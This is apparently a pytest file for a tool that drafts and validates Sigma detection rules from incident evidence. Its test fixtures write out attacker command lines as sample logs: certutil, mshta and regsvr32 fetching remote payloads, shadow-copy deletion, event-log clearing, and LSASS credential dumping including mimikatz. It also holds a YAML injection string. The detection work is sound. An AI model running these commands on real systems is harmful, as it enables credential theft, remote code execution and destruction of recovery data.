"""ADR-012 detection engineering: candidate Sigma rules from case evidence, validated, tested, or a reasoned abstention."""

import uuid

import pytest
import yaml

from app.modules.correlation.workflow import analyze
from app.modules.detection_engineering.sigma.generator import _domain_candidate, detection_candidates, eligibility, serialize
from app.modules.detection_engineering.validation.validator import rule_matches, validate_rule
from app.modules.evidence_domains import scenarios as S
from tests.unit.test_case_synthesis_api import app_instance, auth_settings  # noqa: F401  (fixtures)
from tests.unit.test_multisource_api import Keep, anyio_backend, bearer, setup  # noqa: F401


def _run(records, case_id="case-1"):
    result = analyze(records, digests=[None] * len(records), event_keys=[uuid.uuid4() for _ in records])
    return detection_candidates(case_id, result)


def _rule(**detection):
    return {"title": "t", "id": str(uuid.uuid4()), "status": "experimental", "level": "informational", "tags": ["attack.t1059"],
            "logsource": {"category": "dns"}, "falsepositives": [], "detection": detection}


def test_the_phishing_case_gets_two_validated_rules_and_two_reasoned_abstentions():
    out = _run(S.scenario_c_email_forensic())
    cands = {c["technique_id"]: c for c in out["candidates"]}
    assert set(cands) == {"T1547.001", "T1566.002"}
    for c in cands.values():
        assert c["state"] == "VALIDATED" and c["validation"]["passed"]
        assert all(t["passed"] for t in c["tests"]) and any(t["kind"] == "negative" for t in c["tests"])
        assert c["rule"]["level"] == "informational"  # never inferred from the investigation
        assert yaml.safe_load(c["sigma_yaml"]) == c["rule"]  # round trip
    assert {a["technique_id"]: a["reason_code"] for a in out["abstentions"]} == {"T1566.001": "IOC_HASH_ONLY", "T1055": "TOOL_ASSERTED_ONLY"}
    assert "not a measured" in out["statement"]


def test_the_registry_rule_is_portable_not_tied_to_this_victim():
    reg = next(c for c in _run(S.scenario_c_email_forensic())["candidates"] if c["technique_id"] == "T1547.001")
    text = yaml.safe_dump(reg["rule"]["detection"]).lower()  # the matching logic, not the free-text notes
    for victim_value in ("ws-hr-02", "bob", "invoice.exe", "updater"):
        assert victim_value not in text
    assert reg["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"
    assert len(reg["evidence"]) == 2  # the registry record and the file record that places the program in Downloads


def test_generation_is_deterministic():
    records = S.scenario_c_email_forensic()
    keys = [uuid.uuid4() for _ in records]
    a = detection_candidates("c", analyze(records, digests=[None] * len(records), event_keys=keys))
    b = detection_candidates("c", analyze(records, digests=[None] * len(records), event_keys=keys))
    assert [c["sigma_yaml"] for c in a["candidates"]] == [c["sigma_yaml"] for c in b["candidates"]]


def test_identity_and_cloud_findings_get_a_cloudtrail_rule_or_a_reason():
    out = _run(S.scenario_a_identity_cloud())
    assert [c["technique_id"] for c in out["candidates"]] == ["T1098.003"]
    assert {a["technique_id"]: a["reason_code"] for a in out["abstentions"]} == {
        "T1136.003": "ROUTINE_ADMIN_ACTION", "T1621": "AGGREGATION_NOT_SUPPORTED"}


def test_the_cloudtrail_rule_is_validated_and_keeps_the_principal_out():
    c = next(c for c in _run(S.scenario_a_identity_cloud())["candidates"] if c["technique_id"] == "T1098.003")
    assert c["state"] == "VALIDATED" and c["rule"]["logsource"] == {"product": "aws", "service": "cloudtrail"}
    assert all(t["passed"] for t in c["tests"]) and sum(t["kind"] == "negative" for t in c["tests"]) == 3
    detection = yaml.safe_dump(c["rule"]["detection"]).lower()
    for victim_value in ("alice", "svc-backup2", "acct-prod-01"):
        assert victim_value not in detection
    assert c["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"


def _with_cloud_change(action, role):
    records = S.scenario_a_identity_cloud()
    change = next(r for r in records if r["evidence_type"] == "cloud.config_change")
    change["data"]["action"], change["data"]["role"] = action, role
    return records


def test_a_routine_policy_or_another_providers_call_gets_no_cloud_rule():
    routine = _run(_with_cloud_change("AttachUserPolicy", "ReadOnlyAccess"))
    assert ("T1098.003", "NO_PORTABLE_DISCRIMINATOR") in {(a["technique_id"], a["reason_code"]) for a in routine["abstentions"]}
    azure = _run(_with_cloud_change("Add role assignment", "Owner"))
    assert ("T1098.003", "LOGSOURCE_NOT_CATALOGUED") in {(a["technique_id"], a["reason_code"]) for a in azure["abstentions"]}
    assert not any(c["technique_id"] == "T1098.003" for c in routine["candidates"] + azure["candidates"])


def test_insufficient_or_contradictory_evidence_gets_no_rule():
    assert eligibility("insufficient", []) == "INSUFFICIENT_EVIDENCE"
    assert eligibility("limited", ["CONTRADICTORY_EVIDENCE:outcome"]) == "CONTRADICTORY_EVIDENCE"
    assert eligibility("sufficient", ["IRRELEVANT_EVIDENCE_EXCLUDED"]) is None


def test_a_hostile_evidence_value_cannot_change_the_rule_structure():
    class Obs:
        evidence_type = "network.dns"
        attributes = {"query": "evil.test\ncondition: 'true'\ndetection: {}"}
    class Mapping:
        rule_id, technique_id, tactics = "MAP-T1566.002-LINK-THEN-DNS", "T1566.002", ("initial-access",)
    built, code = _domain_candidate("c", Mapping, [Obs()], [])
    assert built is None and code == "NO_PORTABLE_DISCRIMINATOR"  # such a value never reaches a rule
    rule = _rule(sel={"query": "x"}, condition="sel")
    rule["title"] = "x\ncondition: 'true'\ndetection: {}"
    loaded = yaml.safe_load(serialize(rule))
    assert loaded == rule and loaded["detection"]["condition"] == "sel"  # and the writer escapes any text it is given

def test_matcher_modifiers_lists_and_conditions():
    rule = _rule(sel_a={"query|endswith": [".bad.test", ".worse.test"]}, sel_b={"query": "x.bad.test"},
                 condition="sel_a and not sel_b")
    assert validate_rule(rule)["passed"]
    assert rule_matches(rule, {"query": "Y.BAD.TEST"})  # case-insensitive
    assert not rule_matches(rule, {"query": "x.bad.test"})
    assert not rule_matches(rule, {"query": "bad.test.example"})
    one = _rule(sel_1={"query": "a"}, sel_2={"query": "b"}, condition="1 of sel_*")
    assert rule_matches(one, {"query": "b"}) and not rule_matches(one, {"query": "c"})


def test_the_validator_rejects_what_the_subset_does_not_support():
    bad = _rule(sel={"query|re": ".*"}, condition="sel")
    assert not validate_rule(bad)["passed"]
    unsupported = _rule(sel={"CommandLine": "x"}, condition="sel")
    assert validate_rule(unsupported)["unsupported_fields"] == ["CommandLine"]
    missing = _rule(sel={"query": "x"}, condition="sel and other")
    assert any("undefined selection" in e for e in validate_rule(missing)["errors"])
    extra = {**_rule(sel={"query": "x"}, condition="sel"), "deploy_to": "prod"}
    assert any("unknown top-level key" in e for e in validate_rule(extra)["errors"])


@pytest.mark.anyio
async def test_endpoint_requires_a_current_investigation_and_hides_the_case_from_others(db_session, app_instance):
    client, token, _lead, case = await setup(db_session, app_instance, [], prefix="detect")
    other_client, other_token, _, _ = await setup(db_session, app_instance, [], prefix="detectx")
    base = f"/api/v1/cases/{case.id}"
    url = f"{base}/detections/candidates"
    async with Keep(client), Keep(other_client):
        records = S.scenario_c_email_forensic()
        assert (await client.post(f"{base}/evidence/domain", headers=bearer(token), json={"records": records[:5]})).status_code == 201
        assert (await client.get(url, headers=bearer(token))).status_code == 404  # no investigation yet
        assert (await client.post(f"{base}/investigations/multisource", headers=bearer(token), json={})).status_code == 201
        ok = await client.get(url, headers=bearer(token))
        assert ok.status_code == 200, ok.text
        assert {c["technique_id"] for c in ok.json()["candidates"]} == {"T1547.001", "T1566.002"}
        assert (await client.post(f"{base}/evidence/domain", headers=bearer(token), json={"records": records[5:]})).status_code == 201
        assert (await client.get(url, headers=bearer(token))).status_code == 409  # evidence changed: re-run first
        assert (await other_client.get(url, headers=bearer(other_token))).status_code == 404


def _dns_rule(query):
    class Obs:
        evidence_type = "network.dns"
        attributes = {"query": query}
    class Mapping:
        rule_id, technique_id, tactics = "MAP-T1566.002-LINK-THEN-DNS", "T1566.002", ("initial-access",)
    return _domain_candidate("c", Mapping, [Obs()], [])


@pytest.mark.parametrize("query", ["*.*", "evil.*", "?.?", "a\\b.test", "localhost", "co.uk"])
def test_wildcards_escapes_and_bare_suffixes_never_become_an_indicator_rule(query):
    built, code = _dns_rule(query)
    assert built is None and code == "NO_PORTABLE_DISCRIMINATOR"


@pytest.mark.parametrize("query", ["docs.google.com", "files.s3.amazonaws.com", "evil.github.io", "x.sharepoint.com"])
def test_shared_hosting_domains_get_no_indicator_rule(query):
    built, code = _dns_rule(query)
    assert built is None and code == "SHARED_HOSTING_DOMAIN"


def test_a_domain_rule_has_a_sibling_negative_test():
    built, _ = _dns_rule("pay.invoice-portal.test")
    names = [t["name"] for t in built["tests"]]
    assert "Sibling under the same parent domain" in names


def test_each_distinct_finding_value_gets_its_own_outcome():
    from app.modules.detection_engineering.sigma.generator import detection_candidates as build
    class Verdict:
        def __init__(self, v):
            self.value = v
    class Assessment:
        def __init__(self, v):
            self.verdict, self.reason_codes = Verdict(v), []
    class Mapping:
        rule_id, technique_id, technique_name, tactics, limitation = "MAP-T1566.002-LINK-THEN-DNS", "T1566.002", "Link", ("initial-access",), "x"
        def __init__(self, key):
            self.evidence_keys = (key,)
    class Obs:
        evidence_type, source_system, raw_sha256 = "network.dns", "resolver", "h"
        def __init__(self, key, query):
            self.key, self.attributes = key, {"query": query}
    class Incident:
        events = ()

        def __init__(self, verdict, key, query):
            self.assessment, self.observations, self.mitre = Assessment(verdict), [Obs(key, query)], [Mapping(key)]
    class Result:
        incidents = [Incident("insufficient", "k1", "a.test"), Incident("sufficient", "k2", "evil.test")]
    out = build("c", Result())
    assert [c["rule"]["detection"]["selection_exact"]["query"] for c in out["candidates"]] == ["evil.test"]
    assert [a["reason_code"] for a in out["abstentions"]] == ["INSUFFICIENT_EVIDENCE"]


def test_an_over_long_or_deeply_nested_condition_is_an_error_not_a_crash():
    deep = _rule(s={"query": "x"}, condition="(" * 5000 + "s" + ")" * 5000)
    assert not validate_rule(deep)["passed"]
    negated = _rule(s={"query": "x"}, condition="not " * 5000 + "s")
    assert not validate_rule(negated)["passed"]


def _sysmon(i, **f):
    return {"SourceName": "Microsoft-Windows-Sysmon", "Channel": "Microsoft-Windows-Sysmon/Operational", "Hostname": "ws-fin-07",
            "EventID": "1", "UtcTime": f"2026-01-02 03:04:{i:02d}.000", "ProcessGuid": "{00000000-0000-0000-0000-00000000%04d}" % i,
            "ProcessId": str(100 + i), "User": "LAB\\carol", **f}


WMI = "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
WMI_CHAIN = [
    _sysmon(1, Image=PS, CommandLine="powershell -nop -c whoami", ParentImage=WMI),
    _sysmon(2, Image="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd /c hostname", ParentImage=PS),
]


def test_process_lineage_wmi_spawn_becomes_a_portable_validated_rule():
    out = _run(WMI_CHAIN)
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1047")
    assert c["state"] == "VALIDATED" and c["behaviour"] == "process_lineage" and not c["indicator_rule"]
    assert c["rule"]["logsource"] == {"category": "process_creation", "product": "windows"}
    assert all(t["passed"] for t in c["tests"]) and sum(t["kind"] == "negative" for t in c["tests"]) == 3
    detection = yaml.safe_dump(c["rule"]["detection"]).lower()
    for victim_value in ("ws-fin-07", "carol", "whoami"):
        assert victim_value not in detection
    assert c["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"
    ev = c["evidence"]
    assert len(ev) == 1 and ev[0]["source_system"] == "sysmon" and len(ev[0]["raw_sha256"]) == 64


def test_the_same_interpreter_from_explorer_gets_no_wmi_rule():
    out = _run([_sysmon(1, Image=PS, CommandLine="powershell -nop -c whoami", ParentImage="C:\\Windows\\explorer.exe")])
    assert not any(c["technique_id"] == "T1047" for c in out["candidates"])


def test_the_lineage_rule_matches_wmi_children_only():
    c = next(c for c in _run(WMI_CHAIN)["candidates"] if c["technique_id"] == "T1047")
    rule = c["rule"]
    assert rule_matches(rule, {"ParentImage": "c:\\windows\\system32\\wbem\\wmiprvse.exe", "Image": "C:\\Windows\\System32\\cscript.exe"})
    assert not rule_matches(rule, {"ParentImage": WMI, "Image": "C:\\Windows\\System32\\notepad.exe"})
    assert not rule_matches(rule, {"ParentImage": "C:\\Windows\\System32\\svchost.exe", "Image": PS})


def test_certutil_download_becomes_a_rule_without_the_url():
    url = "http://198.51.100.7/a.exe"
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\certutil.exe", CommandLine=f"certutil -urlcache -split -f {url} C:\\Users\\Public\\a.exe",
                        ParentImage="C:\\Windows\\System32\\cmd.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1105")
    assert c["state"] == "VALIDATED" and all(t["passed"] for t in c["tests"])
    detection = yaml.safe_dump(c["rule"]["detection"]).lower()
    assert "198.51.100.7" not in detection and "public" not in detection and "carol" not in detection
    assert c["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"
    assert not rule_matches(c["rule"], {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache * delete"})


@pytest.mark.parametrize("cmd", ["certutil -urlcache * delete", "certutil -urlcache -split -f \\\\10.0.0.5\\share\\a.exe a.exe",
                                 "certutil -urlcache -f ftp://192.0.2.4/a.exe a.exe"])
def test_certutil_without_a_web_address_abstains_instead_of_a_failing_draft(cmd):
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\certutil.exe", CommandLine=cmd, ParentImage="C:\\Windows\\System32\\cmd.exe")])
    assert not any(c["technique_id"] == "T1105" for c in out["candidates"])
    assert ("T1105", "NO_WEB_ADDRESS") in {(a["technique_id"], a["reason_code"]) for a in out["abstentions"]}


def test_certutil_uses_the_event_that_has_the_address():
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\certutil.exe", CommandLine="certutil -urlcache * delete", ParentImage="C:\\x\\cmd.exe"),
                _sysmon(2, Image="C:\\Windows\\System32\\certutil.exe", CommandLine="certutil -urlcache -f https://198.51.100.9/t.exe t.exe",
                        ParentImage="C:\\x\\cmd.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1105")
    assert c["state"] == "VALIDATED" and "https://198.51.100.9" in c["tests"][0]["event"]["CommandLine"]


def test_a_victim_name_inside_a_generic_constant_is_not_called_machine_specific():
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd.exe", ParentImage=WMI)])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1047")
    assert c["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"
    records = _with_cloud_change("AttachUserPolicy", "AdministratorAccess")
    for r in records:
        if r["evidence_type"].startswith("cloud."):
            r["data"]["actor"] = "admin"
    cloud = next(c for c in _run(records)["candidates"] if c["technique_id"] == "T1098.003")
    assert cloud["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"


def test_the_cloud_template_finds_the_qualifying_call_and_names_the_right_reason():
    records = S.scenario_a_identity_cloud()
    change = next(r for r in records if r["evidence_type"] == "cloud.config_change")
    extra = {**change, "data": {**change["data"], "action": "PutUserPolicy", "role": "inline-x"},
             "event_time": "2026-11-03T09:13:00Z", "evidence_id": "ct-put"}
    out = _run(records[:-1] + [extra, change])
    assert any(c["technique_id"] == "T1098.003" for c in out["candidates"])
    only_put = _run(_with_cloud_change("PutUserPolicy", "inline-x"))
    assert ("T1098.003", "NO_TEMPLATE") in {(a["technique_id"], a["reason_code"]) for a in only_put["abstentions"]}


def test_the_same_rule_in_two_incidents_keeps_both_incidents_evidence():
    late = [_sysmon(40, Image=PS, CommandLine="powershell -c hostname", ParentImage=WMI, Hostname="ws-ops-03")]
    late[0]["UtcTime"] = "2026-01-02 09:30:40.000"
    out = _run(WMI_CHAIN + late)
    wmi = [c for c in out["candidates"] if c["technique_id"] == "T1047"]
    assert len(wmi) == 1 and wmi[0]["also_in_incidents"] == [3] and len(wmi[0]["evidence"]) == 2


SYS32 = "C:\\Windows\\System32\\"
CMD_CASES = [
    ("T1564.003", SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop -w hidden -c \"whoami /groups\""),
    ("T1059.001", SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"),
    ("T1053.005", SYS32 + "schtasks.exe", "schtasks /create /sc onlogon /tn OneDriveSync /tr \"powershell -file C:\\Users\\carol\\AppData\\Local\\s.ps1\""),
    ("T1218.005", SYS32 + "mshta.exe", "mshta.exe http://198.51.100.40/page.hta"),
    ("T1218.010", SYS32 + "regsvr32.exe", "regsvr32 /s /n /u /i:http://198.51.100.41/x.sct scrobj.dll"),
    ("T1490", SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"),
    ("T1140", SYS32 + "certutil.exe", "certutil -decode C:\\Users\\carol\\a.txt C:\\Users\\carol\\a.exe"),
    ("T1070.001", SYS32 + "wevtutil.exe", "wevtutil.exe cl Security"),
]


@pytest.mark.parametrize("technique,image,cmd", CMD_CASES)
def test_each_command_line_finding_becomes_a_portable_validated_rule(technique, image, cmd):
    out = _run([_sysmon(1, Image=image, CommandLine=cmd, ParentImage="C:\\Windows\\explorer.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == technique)
    assert c["state"] == "VALIDATED" and c["validation"]["passed"], c["validation"]
    assert all(t["passed"] for t in c["tests"]) and sum(t["kind"] == "negative" for t in c["tests"]) == 3
    assert c["tests"][0]["event"]["CommandLine"] == cmd  # the case's own record is the first positive
    detection = yaml.safe_dump(c["rule"]["detection"]).lower()
    for victim_value in ("ws-fin-07", "carol", "198.51.100", "onedrivesync"):
        assert victim_value not in detection
    # very short switches (-e, /i:) are flagged honestly even though the program name narrows them
    want = "HIGH_RISK" if technique in ("T1059.001", "T1218.010", "T1218.005", "T1070.001") else "LOWER_RISK_UNMEASURED"
    assert c["false_positive_assessment"]["band"] == want


@pytest.mark.parametrize("technique,image,cmd", [
    ("T1564.003", SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -w  hidden -c whoami"),  # two spaces
    ("T1053.005", SYS32 + "schtasks.exe", "schtasks /create /sc daily /tn Backup /tr \"C:\\Program Files\\Backup\\run.exe\""),
    ("T1218.005", SYS32 + "mshta.exe", "mshta.exe C:\\Apps\\local.hta"),
])
def test_a_record_outside_the_portable_rule_abstains_with_a_reason(technique, image, cmd):
    out = _run([_sysmon(1, Image=image, CommandLine=cmd, ParentImage="C:\\Windows\\explorer.exe")])
    assert not any(c["technique_id"] == technique for c in out["candidates"])
    reasons = {(a["technique_id"], a["reason_code"]) for a in out["abstentions"]}
    if technique != "T1564.003" or any(t == technique for t, _ in reasons):
        assert (technique, "OBSERVED_FORM_NOT_COVERED") in reasons, reasons


@pytest.mark.parametrize("image,cmd", [
    ("C:\\Tools\\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\l.dmp"),
    (SYS32 + "rundll32.exe", "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 652 C:\\Users\\Public\\x.dmp full"),
    ("C:\\Users\\Public\\m.exe", "m.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit"),
])
def test_each_lsass_dump_form_gets_the_validated_rule(image, cmd):
    out = _run([_sysmon(1, Image=image, CommandLine=cmd, ParentImage="C:\\Windows\\System32\\cmd.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1003.001")
    assert c["state"] == "VALIDATED" and all(t["passed"] for t in c["tests"]), [(t["name"], t["passed"]) for t in c["tests"]]
    detection = yaml.safe_dump(c["rule"]["detection"]).lower()
    assert "public" not in detection and "652" not in detection and "carol" not in detection


@pytest.mark.parametrize("technique,image,cmd", [
    ("T1053.005", SYS32 + "schtasks.exe", "schtasks /create /sc minute /mo 30 /tn Upd /tr %APPDATA%\\upd.exe"),
    ("T1053.005", SYS32 + "schtasks.exe", "schtasks /create /sc onstart /tn Svc /tr C:\\ProgramData\\svc.exe"),
    ("T1218.005", SYS32 + "mshta.exe", "mshta.exe C:\\Users\\bob\\Downloads\\invoice.hta"),
])
def test_review_found_attacker_forms_now_get_a_rule(technique, image, cmd):
    out = _run([_sysmon(1, Image=image, CommandLine=cmd, ParentImage="C:\\Windows\\explorer.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == technique)
    assert c["state"] == "VALIDATED" and all(t["passed"] for t in c["tests"])
    assert "bob" not in yaml.safe_dump(c["rule"]["detection"]).lower()


@pytest.mark.parametrize("image,cmd", [
    (SYS32 + "wbadmin.exe", "wbadmin delete catalog -quiet"),
    (SYS32 + "bcdedit.exe", "bcdedit /set {default} bootstatuspolicy ignoreallfailures"),
    (SYS32 + "wbem\\wmic.exe", "wmic shadowcopy delete /nointeractive"),
])
def test_every_recovery_inhibition_tool_gets_the_same_rule(image, cmd):
    out = _run([_sysmon(1, Image=image, CommandLine=cmd, ParentImage="C:\\Windows\\System32\\cmd.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1490")
    assert c["state"] == "VALIDATED" and all(t["passed"] for t in c["tests"])
    assert c["rule"]["detection"]["condition"] == "1 of selection_*" and "selection_image" not in c["rule"]["detection"]


def test_office_spawning_an_interpreter_becomes_a_portable_rule():
    word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd /c C:\\Users\\carol\\AppData\\Local\\Temp\\inv.bat",
                        ParentImage=word)])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1204.002")
    assert c["state"] == "VALIDATED" and c["behaviour"] == "process_lineage"
    assert all(t["passed"] for t in c["tests"]) and sum(t["kind"] == "negative" for t in c["tests"]) == 3
    detection = yaml.safe_dump(c["rule"]["detection"]).lower()
    for victim_value in ("ws-fin-07", "carol", "inv.bat"):
        assert victim_value not in detection
    assert c["false_positive_assessment"]["band"] == "LOWER_RISK_UNMEASURED"
    assert rule_matches(c["rule"], {"ParentImage": "c:\\program files\\microsoft office\\root\\office16\\onenote.exe",
                                    "Image": "C:\\Windows\\System32\\certutil.exe"})
    assert not rule_matches(c["rule"], {"ParentImage": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                                        "Image": "C:\\Windows\\System32\\cmd.exe"})


def test_office_template_lists_match_the_mapping_rule():
    from app.modules.correlation.mitre_endpoint import OFFICE_CHILDREN, OFFICE_PARENTS
    from app.modules.detection_engineering.sigma.generator import OFFICE_CHILDREN_SHOWN, OFFICE_PARENTS_SHOWN
    assert {p.strip("\\").lower() for p in OFFICE_PARENTS_SHOWN} == set(OFFICE_PARENTS)
    assert {c.strip("\\").lower() for c in OFFICE_CHILDREN_SHOWN} == set(OFFICE_CHILDREN)


@pytest.mark.parametrize("parent", ["C:/Program Files/Microsoft Office/root/Office16/WINWORD.EXE", "WINWORD.EXE"])
def test_office_parent_written_without_a_windows_path_abstains_instead_of_drafting(parent):
    """The mapping reads the parent's base name; the portable rule needs a full path. A record the rule cannot match must abstain."""
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd /c x", ParentImage=parent)])
    assert not [c for c in out["candidates"] if c["technique_id"] == "T1204.002"]
    assert any(a["technique_id"] == "T1204.002" and a["reason_code"] == "OBSERVED_FORM_NOT_COVERED" for a in out["abstentions"])


def test_office_template_uses_a_record_the_rule_matches_when_another_does_not():
    word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    out = _run([_sysmon(1, Image="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd /c a", ParentImage="WINWORD.EXE"),
                _sysmon(2, Image="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd /c b", ParentImage=word)])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1204.002")
    assert c["state"] == "VALIDATED" and all(t["passed"] for t in c["tests"])


def test_certutil_decode_rule_does_not_match_a_file_name_containing_decode():
    out = _run([_sysmon(1, Image=SYS32 + "certutil.exe", CommandLine="certutil -decode C:\\Users\\carol\\a.txt C:\\Users\\carol\\a.exe",
                        ParentImage="C:\\Windows\\System32\\cmd.exe")])
    c = next(c for c in out["candidates"] if c["technique_id"] == "T1140")
    assert not rule_matches(c["rule"], {"Image": SYS32 + "certutil.exe", "CommandLine": "certutil -hashfile C:\\tools\\base64-decoder.exe SHA256"})
    assert rule_matches(c["rule"], {"Image": SYS32 + "certutil.exe", "CommandLine": "certutil -decodehex a.hex a.dll"})


def test_a_log_cleared_finding_seen_only_as_security_event_1102_names_the_log_source():
    rec = {"SourceName": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Hostname": "ws1", "EventID": "1102",
           "TimeCreated": "2026-01-02T03:04:05.000Z", "SubjectUserName": "admin"}
    out = _run([rec])
    assert not [c for c in out["candidates"] if c["technique_id"] == "T1070.001"]
    assert any(a["technique_id"] == "T1070.001" and a["reason_code"] == "LOGSOURCE_NOT_CATALOGUED" for a in out["abstentions"])
